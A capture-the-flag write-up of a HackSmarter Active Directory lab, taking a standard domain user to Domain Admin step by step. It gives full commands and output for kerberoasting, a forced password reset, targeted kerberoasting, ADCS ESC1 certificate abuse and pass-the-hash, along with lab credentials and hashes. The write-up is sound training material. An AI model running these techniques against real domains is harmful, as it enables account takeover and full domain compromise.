---
title: Arasaka @ HackSmarter 
date: 2026-08-06 11:26:00 +0100
categories: [Active Directory]
tags: [kerberoast, adcs, evil-winrm]
image:
  path: /assets/arasaka.webp
---

**Platform:** [HackSmarter](https://www.hacksmarter.org/)

**Lab:** [Arasaka](https://www.hacksmarter.org/courses/f618f837-3060-40a3-81cf-31beeaadf37a/take)

**Difficulty:** Easy



## Scenario

Starting as a member of the Hack Smarter Red Team, this is an assumed breach engagement. I'm handed valid credentials for a standard domain user, `faraday`, and the goal is to escalate from there to Domain Admin. No initial foothold to find, just a user and a domain, so the whole box is really about ACL and ADCS abuse once I'm authenticated.

Starting credentials:

```
faraday:hacksmarter123
```

## Enumeration

### Nmap

First thing, basic port scan to see what's actually exposed before I touch anything AD-specific.

```
~> nmap 10.1.67.112 -sVC --min-rate 1000
PORT     STATE SERVICE       VERSION
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
```

88, 445, 636 all open is the usual DC fingerprint, so this is a domain controller, not a member server. LDAPS on 636 also gives the domain name for free: `hacksmarter.local`. I add that and `DC01.hacksmarter.local` to `/etc/hosts` early since most of the AD tooling resolves by name internally and will complain or silently misbehave if it can't.

### SMB

With valid creds in hand the first thing I always check is share access, since misconfigured shares are the laziest possible way to get a foothold and it costs nothing to check before going down the ACL/kerberoasting route.

```
~> nxc smb 10.1.67.112 -u faraday -p 'hacksmarter123' --shares
SMB  10.1.67.112  445  DC01  [+] hacksmarter.local\faraday:hacksmarter123
SMB  10.1.67.112  445  DC01  Share       Permissions  Remark
SMB  10.1.67.112  445  DC01  ADMIN$                   Remote Admin
SMB  10.1.67.112  445  DC01  C$                       Default share
SMB  10.1.67.112  445  DC01  IPC$        READ         Remote IPC
SMB  10.1.67.112  445  DC01  NETLOGON    READ         Logon server share
SMB  10.1.67.112  445  DC01  SYSVOL      READ         Logon server share
```

Just the defaults, nothing writable and nothing interesting dropped in SYSVOL (no GPP passwords, no leftover scripts). So the creds are confirmed good and auth works, but there's no shortcut here. That confirms this is meant to be an ACL/Kerberos abuse chain rather than a file-based foothold, so next step is BloodHound.

## Kerberoasting `alt.svc`

I run BloodHound with `faraday`'s creds to map out the domain. The first thing worth checking in any AD box is which accounts are kerberoastable, since it's cheap to attempt and low password accounts are common on service accounts that nobody rotates. BloodHound flags `alt.svc` as kerberoastable.

<img width="1097" height="649" alt="image" src="https://github.com/user-attachments/assets/ac60be5b-a128-4c24-9462-da964ae0543d" />


```
~> impacket-GetUserSPNs hacksmarter.local/faraday:hacksmarter123 -request

ServicePrincipalName            Name     PasswordLastSet              LastLogon
-------------------------------  -------  ---------------------------  ---------
AI/blackwall.hacksmarter.local  alt.svc  2025-09-21 16:07:42.894050   <never>
```

`<never>` logged on is a decent tell that this is a service account that just sits there with a static password, which usually means weaker password hygiene than a human account. Worth a shot against rockyou before trying anything fancier.

```
~> john alt.svc_hash --wordlist=/usr/share/wordlists/rockyou.txt
babygirl1 (?)
```

Cracks instantly, confirming the hunch.

```
~> nxc smb 10.1.67.112 -u alt.svc -p 'babygirl1'
SMB  10.1.67.112  445  DC01  [+] hacksmarter.local\alt.svc:babygirl1
```

With `alt.svc` compromised, I go back to BloodHound and check what this account can actually do, rather than assuming it's a dead end just because it's a low-privileged service account. It has `GenericAll` on `yorinobu`.

## Compromising `yorinobu`

GenericAll is about as good as an edge gets, it's full control over the target object. No need to crack anything or go through Kerberos, I can just force a password reset directly.

```
~> net rpc password yorinobu Password123 -U 'hacksmarter.local/alt.svc%babygirl1' -S 10.1.67.112

~> nxc smb 10.1.67.112 -u yorinobu -p 'Password123'
SMB  10.1.67.112  445  DC01  [+] hacksmarter.local\yorinobu:Password123
```

<img width="655" height="331" alt="image" src="https://github.com/user-attachments/assets/f1fde2fc-1459-4537-bd77-a21c146506dd" />


Takes right away. Checking group membership, `yorinobu` is in Remote Desktop and Remote Management Users, so I'd have an interactive foothold here already if I wanted it (RDP or evil-winrm both work). But the goal is Domain Admin, not just a shell, so before doing anything with that access I check what `yorinobu` can reach in the ACL graph. Turns out it has `GenericWrite` on `soulkiller.svc`.


<img width="666" height="347" alt="image" src="https://github.com/user-attachments/assets/60a433cb-8e50-42e2-8d2c-b4e8fd1d52db" />


## Targeted kerberoasting `soulkiller.svc`

GenericWrite isn't full control like GenericAll, but it's enough to write attributes on the target object, including the `servicePrincipalName` attribute. That means even if the account has no SPN set right now, I can add one myself, request a TGS for it, and kerberoast it as if it were kerberoastable from the start. This is the targeted kerberoasting technique rather than the classic one.

```
~> python3 targetedKerberoast.py -v -d hacksmarter.local -u 'yorinobu' -p Password123
[+] Printing hash for (Soulkiller.svc)
$krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$...
[VERBOSE] SPN removed successfully for (Soulkiller.svc)
```

Good tool etiquette here, it removes the fake SPN afterward so the account is left in its original state rather than leaving an artifact behind. Cracking the resulting hash:

```
~> john soulkiller.hash --wordlist=/usr/share/wordlists/rockyou.txt
MYpassword123# (?)
```

```
~> nxc smb 10.1.67.112 -u soulkiller.svc -p 'MYpassword123#'
SMB  10.1.67.112  445  DC01  [+] hacksmarter.local\soulkiller.svc:MYpassword123#
```

Another service account down. At this point I check BloodHound again for `soulkiller.svc`'s edges and there's nothing obvious pointing further along the ACL chain, so the next thing to check on any modern AD box is ADCS, since misissued certificate templates are one of the most common privesc paths these days and are easy to miss if you only think in terms of ACLs.

## ADCS - ESC1 via `AI_Takeover` template

```
~> certipy-ad find -u 'soulkiller.svc' -p 'MYpassword123#' -dc-ip 10.1.67.112 -dc-host DC01.hacksmarter.local -vulnerable
```

The `AI_Takeover` template stood out:

- Enrollee Supplies Subject: `true`
- Client Authentication: `true`
- Enrollment rights granted to `HACKSMARTER.LOCAL\Soulkiller.svc`
- Flagged by Certipy as `ESC1`

The combination of those first two is what makes it exploitable. Enrollee Supplies Subject means the requester gets to choose the subject name (the UPN) on the cert rather than the CA deciding it, and Client Authentication means that cert can actually be used to authenticate as that identity via Kerberos PKINIT. Put together, any principal with enrollment rights, in this case `soulkiller.svc`, can request a certificate claiming to belong to any account at all, including Domain Admin, and then use that cert to log in as them. That's the textbook ESC1 scenario.

### Requesting a cert as `the_emperor`

I picked `the_emperor` as the target identity since BloodHound showed it sitting in Domain Admins.

```
~> certipy-ad req -u soulkiller.svc -p 'MYpassword123#' -dc-ip 10.1.67.112 -target 10.1.67.112 \
   -ca hacksmarter-DC01-CA -template AI_Takeover -upn 'the_emperor@hacksmarter.local'
[*] Got certificate with UPN 'the_emperor@hacksmarter.local'
[*] Saving certificate and private key to 'the_emperor.pfx'
```

### Converting the cert to an NT hash

A cert alone isn't directly usable with most tooling, so I use certipy's auth mode to do PKINIT with it, pull the TGT, and have it recover the NT hash via U2U so I can use it anywhere that accepts pass-the-hash.

```
~> certipy-ad auth -pfx the_emperor.pfx -username the_emperor -domain hacksmarter.local -dc-ip 10.1.67.112
[*] Got TGT
[*] Got hash for 'the_emperor@hacksmarter.local': aad3b435b51404eeaad3b435b51404ee:d87640b0d83dc7f90f5f30bd6789b133
```

## Compromising `the_emperor` and getting root

```
~> evil-winrm -i hacksmarter.local -u the_emperor -H 'd87640b0d83dc7f90f5f30bd6789b133'

*Evil-WinRM* PS C:\Users\the_emperor\Documents>
```

```
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
fcf1dd0f08d1068a2f151fd2ec5ecf05
```

Domain Admin, box done.

## Chain summary

```
faraday (initial creds)
  -> kerberoast alt.svc -> cracked (babygirl1)
  -> GenericAll on yorinobu -> password reset
  -> GenericWrite on soulkiller.svc -> targeted kerberoast -> cracked (MYpassword123#)
  -> ESC1 on AI_Takeover template -> cert as the_emperor -> NT hash
  -> evil-winrm as the_emperor -> Domain Admin
```

Looking back at it, the whole path is really three separate misconfigurations chained together rather than one single bug. None of these alone would necessarily get you to Domain Admin, but stacked on top of each other they form a direct line from a standard domain user to full compromise. Fixing any one link breaks the chain.
